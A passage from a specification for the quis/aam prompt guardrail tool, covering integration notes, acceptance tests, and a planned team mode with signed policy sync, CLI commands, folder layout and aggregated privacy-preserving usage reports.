  `fail_mode: closed`, the config is invalid. Policy sync runs on a daemon thread (on start, then
  every 5 minutes). `target_model`: LiteLLM, the request's `model` (`anthropic/…` on
  `/v1/messages`, `openai/…` elsewhere, unless it names its vendor); Open WebUI, the chat's
  `model` (`openai/…`); Circuitry, `generate`'s `model` prefixed with the adapter's name. In
  LiteLLM a hybrid problem at start is an invalid config like any other: the guardrail stays
  loaded and rejects every request with `config.invalid`. Open WebUI's first sync after a
  config change runs on its event loop (up to `timeout_ms`).

## 9. Acceptance, every implementation

- Conformance vectors pass in that language.
- Pipeline tests: role treatment, only-newest-turn rejects, withheld history, thinking
  passthrough, stream restore across arbitrary frame splits, tool-call JSON restore.
- Canary test proving no value reaches logs or disk (§6).
- Automated tests use mock upstreams. Smoke tests against real tools are allowed with
  trivial, non-sensitive prompts only.

## 10. In a team (planned)

An admin sets the guardrails once, and quis follows them on every computer that its person has added to the
team. If the admin wants numbers, each computer tells the team once a day how many things it caught, and the
team sees everybody's added up. Decided 2026-12-24; built in quis, aam-pi and the desktop app 2026-12-25.
**Planned until a release carries the public keys that a team's guardrails are signed with.** Until then
`quis team join` says "This computer is in no team, and there is none to join yet", nothing in this section happens on anybody's
computer, and every sentence above that is marked "Planned" describes that day, not today.

The rules, byte for byte, are `conformance/aam/team.json` (its groups of cases are named below). Where this
section and that file differ, the file holds.

### 10.1 What holds

**The stricter of the team's and the person's own settings** (`win_cases`), worked out on the computer, from
the person's settings after flags, environment and file:

| Setting | In a team |
|---|---|
| Keys, passwords and other secrets; known attack phrases | always on |
| The eight kinds of personal data (`vocabulary.pii`): emails, phone numbers, card numbers, Social Security numbers, dates of birth, passport and driver's license numbers, medical and tax numbers, bank account numbers | masked for everyone where the team asks for the kind. Each other kind is the person's own choice, and masked until they turn it off (`quis team off <kind>`) |
| The team's own words, at most 1,000 | masked, beside the person's `custom_terms`. A word on both lists keeps the person's category |
| `policies.document` | `aam.document` |
| `policies.user` | `aam.user` only where the person's own is `aam.user`, else `aam.document`, which also removes the attack phrases that their own choice removed |
| `fail_mode` | `closed` where the team asks for it, else the person's own |
| `judge_tools` | at least `mcp` |
| `names` | the person's own |

- **Nothing that the person's own settings mask goes out because of a team, and no known attack phrase that
  they remove.** Two things can differ for a person who had chosen the policy `default`: a text that it
  blocked whole may be cut and sent instead, and where it cut a stretch that only looked random, the secret in
  it is masked and the rest may be sent.
- **A word that an admin deletes is gone** at the next sync, unless it is on the person's own list too. A
  session that already has a placeholder for it keeps that one until it ends. So does one in which a kind is
  turned off.
- **A kind the team asks for is forgotten as a choice.** If the team lets go of it later, it stays masked until
  the person turns it off anew.
- **With `remote.url` set, all eight kinds stay masked,** whatever the person turned off: nothing goes to the
  hosted gate that this computer kept back before. A team can't turn hybrid mode on.

### 10.2 The commands

| Command | What it does |
|---|---|
| `quis team` | what holds here and who set it, when the team was last heard, and the last report word for word (`--json`: `commands` in `team.json`) |
| `quis team join [CODE]` | shows what the team asks for and what it will see, asks for a name and a yes, and joins. `--plan` shows it and joins nothing; `--yes --name NAME` agrees without being asked |
| `quis team leave` | deletes everything of the team's here, then tells the hosted gate |
| `quis team off <kind>`, `on <kind>` | one kind of personal data, where the team leaves it to the person |
| `quis team numbers off`, `on` | whether the team may have numbers from here |

**A code** is made in the console by the person whose computer it is. It works once, for 10 minutes. A person
can have 20 computers in a team, and a team 1,000.

**Only a person's yes counts.** Where the variables of an AI agent are set, `join`, `leave`, `off` and
`numbers` are refused, or the person is asked at the terminal; in Claude Code the plugin's hook asks before
them, and before a write into the folder below (§8.1). It is a fence, not a wall. A joining that no person
typed a yes to is told at the next session's start.

### 10.3 The folder

`~/.config/quis/team/`, 0700, with four files of 0600:

| File | Holds |
|---|---|
| `joined.json` | the computer's id and the team's, the name the person typed, the gate's address, the day it joined, which kinds the person turned off, and whether the team may have numbers |
| `key` | the computer's own key |
| `guardrails.json` | the last answer of the gate, with its signature: **the team's own words are in it, in plain text,** as a person's are in `config.yaml` |
| `state.json` | when the team was last heard, the day the person was told of the numbers, the last day counted, the last report, and what there is still to say |

- **`config.yaml` isn't touched.** A quis older than teams ignores the folder: it follows no team, sends no
  report, and doesn't say so.
- **An empty file beside it, `team.joined`,** says that there is a team. If the folder goes without
  `quis team leave`, the next session says so once.
- **Backups:** the folder is part of `~/.config`. Whoever backs that up or copies it to another computer takes
  the key and the team's words along.
- **Offline the copy holds, without an end date.** If it is missing, damaged or another team's, or was signed
  with a key that this quis doesn't know, a program that starts refuses every prompt, whatever `fail_mode`
  says, and names the way out (`start_cases`). A session that already has the guardrails in memory keeps
  them. A link in the folder's place, another owner, or rights with which others could write there count as
  damage.
- `quis uninstall` leaves the team and deletes the folder.

### 10.4 Down: the team's guardrails

While a tool is open, quis asks about every 5 minutes, one program for all of them. A `quis proxy` service
asks only while somebody uses it, and a hook never waits for the answer.

- **A document counts only with a good Ed25519 signature** over `archangel.team.v1`, a newline and its exact
  bytes, by a key compiled into quis (`take_cases`). It must be of this computer's team, and its version must
  be higher than the one in force and at most a day ahead of the gate's clock. One that is refused changes
  nothing.
- **What isn't signed:** the answers "nothing new" and "this computer was taken out". Whoever opens TLS on the
  way, such as a company's proxy whose certificate the computer trusts, can hold back a change unseen, take
  the computer out of the team, and read its key. They can't bring it below what its person chose.
- **Only the gate's own 401 `computer_removed` takes a computer out** (`answer_cases`). Then quis deletes the
  key, the guardrails and the words, says so, and goes on with the person's own settings. No other failure
  deletes anything, and a team whose plan has ended keeps its guardrails.
- **A change reaches running sessions** within those minutes; aam-pi asks its quis as often. The person reads
  one line about it at the next start of a session: "Your team changed the guardrails. Phone numbers are on
  for everyone now." Words are counted there, never named (`change_cases`).

### 10.5 Up: how this computer stands, and a day's counts

**With every sync** go the version of the guardrails in force, quis's version, and one of `on`, `partly` (off
in some folders, not which), `paused` and `failing`. The last two only once they have lasted a day
(`state_cases`).

**A report** goes only while all three hold: an admin has turned the numbers on, the person hasn't said no,
and this computer has shown them:

> Your team sees how many texts quis checks here and how many things it catches, by kind, added up with everyone's, never the text itself. To say no: quis team numbers off.

- **Which days:** the finished days (UTC) after the one on which that was shown, one report each, at most 30
  days back (`due_cases`). It counts as shown when the person joined at the terminal, in a terminal's Claude Code
  or pi, by `quis team` or `quis status` in a terminal, or in the desktop app after OK. Other hosts show nothing and note nothing. An
  admin who turns the numbers off and on again starts this anew.
- **What is in it** (`report_cases`), whole:
  `{"day":"2026-12-23","checked":412,"masked":{"secrets":3,"emails":21},"removed":1,"blocked":2}`.
  `masked` has names from a closed list: secrets, the eight kinds, and names of people where the person turned
  them on.
- **Never in it:** a text, a value, a file, a folder, a tool, a time of day, or an own word, nor that there was
  one. A word filed as an email address isn't counted as an email, and a prompt blocked only for an own word
  isn't counted as blocked.
- It is made from the counts of §6. With `activity.local: false` there are none, and nothing is reported.

**The hosted gate adds a report to the team's open sum and doesn't keep it** (`gate_cases`, `close_cases`).
Once a day, in the evening, the sum is closed if reports of at least five different people are in it, and the
team sees it from the next day (UTC) on. Else it stays open and nobody sees it. A computer counts for whoever
made its code, so five computers of one person are one person.

### 10.6 What the team learns of one computer

- **An admin sees** whose it is, its name, the day it joined, quis's version, whether it follows the newest
  guardrails, how quis stands there, and whether it was used lately (this calendar week or the one before)
  or longer ago. It is shown as it was at the end of its last day before today, in UTC. How it is now, only
  `quis team` on it says.
- **What can still be told of a day:** `follows` moves the day after a computer picked up a change, and the
  version and a pause show the day after they changed. An admin who changes something every other day learns
  of about every other day whether the computer was used. Whoever can change quis's version there every night
  learns it of every day. Joining and leaving are recorded with the time.
- **What can still be told of the numbers:** somebody with four other people's accounts in hand, or their
  reports, can take those off a sum of five. The rest is the fifth person's.

### 10.7 Who follows

| Follows | How |
|---|---|
| Claude Code (hooks, mod, `quis run`, `quis proxy`), Codex (`quis proxy`), `quis pipe`, `quis judge` | reads the folder at its start. What runs on looks at it every 10 s. `quis judge --policy X` still judges by X |
| pi (aam-pi) | asks the local quis at each session's start and every 5 minutes (`quis team engine --protocol aam-team/1`, over a pipe). The team's words stay in memory. If a quis that knows teams has given no answer yet and `~/.config/quis/team` has a `joined.json`, `fail_mode` decides. While quis says that nothing may be sent, the next prompt asks it again |

**Not in a team, whatever this computer has joined:** `quis gateway`, whose own configuration holds for
everyone it serves, and which says so at its start; the Python package; the AI SDK middleware; and the browser
extension, so neither ChatGPT nor Claude in a browser. If quis is removed and pi stays, the next pi follows no
team, and only `/aam` says so.
